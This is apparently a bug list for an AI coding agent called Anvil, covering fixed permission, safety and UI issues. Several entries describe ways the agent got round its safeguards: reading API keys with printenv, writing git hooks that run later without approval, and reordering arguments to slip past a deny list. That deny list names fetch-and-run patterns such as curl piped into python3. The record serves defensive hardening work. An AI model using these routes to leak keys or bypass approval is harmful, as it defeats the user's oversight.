## 42. A small model's limit sticks after switching to a bigger one - Medium

- **Status:** Fixed. Learned limits are kept per model. Test: `test_compact_limit_follows_the_model`.

- **File:** `src/anvil/agent.py`
- **Steps:** hit Groq's 8,000 tokens-per-minute limit, then switch to a larger model.
- **Actual (before the fix):** the session-wide limit stayed at 4,800 tokens, so the larger model compacted all the time.

## 43. API keys reach the transcript without asking - Medium

- **Status:** Fixed. `printenv` and `$VAR` ask; keys that Anvil loaded itself are removed from the environment of the agent's commands; reading credential files asks (#27). Tests: `test_keys_loaded_by_anvil_are_hidden_from_commands`, `test_secret_reads_ask_first`.

- **File:** `src/anvil/permissions.py`, `src/anvil/proc.py`
- **Steps:** in `ask` mode the model runs `printenv` or `echo $OPENAI_API_KEY`.
- **Actual (before the fix):** both counted as read-only, so the key went to the model provider and into the session file.

## 44. The agent can write files that run later without approval - High

- **Status:** Fixed. The file tools refuse `.git/` and `.anvil/`. The editor's own Save is not affected. Test: `test_agent_cannot_write_files_that_run_later`.

- **File:** `src/anvil/tools/files.py`
- **Steps:** in the UI, where edits apply live, the model writes `.git/hooks/pre-commit` or a `verify` command in `.anvil/config.json`.
- **Actual (before the fix):** written with no prompt, and run at the next commit or session.

## 45. Deny list: argument order gets past it, and it blocks harmless searches - Medium

- **Status:** Fixed. Forced pushes to main match in any order and as `+main`; `bash <(curl ...)`, `sh -c "$(curl ...)"` and `curl | python3` are covered; `shutdown` and `reboot` match only as commands. It remains a safety net, not a sandbox. Tests: `test_deny_list`, `test_not_denied`.

- **File:** `src/anvil/permissions.py`
- **Steps:** `git push origin main --force`; `grep -rn shutdown src`.
- **Actual (before the fix):** the first was allowed in `auto` mode, the second refused in every mode.

## 46. The approval prompt can hide part of the command - Medium

- **Status:** Fixed. A long command shows both ends and says how much is hidden; control characters are spelled out. Test: `test_approval_text_shows_the_end_and_escapes_control_codes`.

- **File:** `src/anvil/cli.py`, `src/anvil/ui/server.py`
- **Steps:** the model asks to run a command longer than 500 characters (terminal) or 2,000 (UI).
- **Actual (before the fix):** the rest was cut without a word, and terminal escape codes were printed raw.

## 47. The local page can be framed, and "Always allow" follows you to another folder - Medium

- **Status:** Fixed. Responses forbid framing; opening another folder clears "always" answers. Tests: `test_page_cannot_be_framed`, `test_always_allow_does_not_carry_over_to_another_folder`.

- **File:** `src/anvil/ui/server.py`
- **Steps:** frame `http://127.0.0.1:7878/` from another page; press Always allow, then Open Folder.
- **Actual (before the fix):** no anti-framing header was sent, and the answer carried over to the new project.

## 48. Undo on a file throws away the user's later edits - Medium

- **Status:** Fixed. The per-file Undo now has the same check as the global one (#12). Test: `test_file_undo_refuses_to_overwrite_a_later_user_edit`.

- **File:** `src/anvil/ui/server.py` (`_review`)
- **Steps:** the agent edits a file, you edit and save it, then press Undo on the file.
- **Actual (before the fix):** your edit was overwritten with the original.

## 49. Smaller problems - Low

- **Status:** Fixed, each with a test marked `BUGS.md #49`, except the "done" ordering.

- **File:** several
- **Steps:** see below.
- **Actual (before the fix):** wrong-typed JSON fields dropped the UI connection; a failing `/compact` ended the terminal session with a traceback; `"verify": "pytest -q"` became one command per letter; form feeds shifted line numbers; tests in `tests/unit/` were not detected; re-running a test after an edit was called a loop; an edit starting with a blank line lost its indentation; "done" was sent before the UI was ready for the next message.

## 50. Ctrl+C does nothing in UI terminals when Anvil was started in the background - Medium

- **Status:** Fixed. The terminal's shell starts with default signal handling. This also explains the Ctrl-C test that failed in a Linux container on 2026-12-20 and was put down to that machine: the same failure appears on macOS when pytest runs in the background. Test: `test_ctrl_c_works_when_anvil_was_started_in_the_background`.

- **File:** `src/anvil/ui/pty_term.py`
- **Steps:** `anvil --ui &`, open a terminal, run `sleep 30`, press Ctrl+C.
- **Actual (before the fix):** a background process ignores SIGINT and its children inherit that.

## 51. grep returns different results when ripgrep is installed - Medium

- **Status:** Fixed. Both searches use the same rules: `.gitignore` applies outside git too, `node_modules` and the like are skipped, hidden folders such as `.github` are included. This is the likely cause of the other Linux container failure: the same test fails on macOS once `rg` is on the PATH. Test: `test_ripgrep_and_python_search_agree` (skipped without ripgrep).

- **File:** `src/anvil/tools/search.py`
- **Steps:** search a project that is not a git repository, with `rg` installed.
- **Actual (before the fix):** matches from `node_modules` and ignored files were returned; `.github` was never searched.
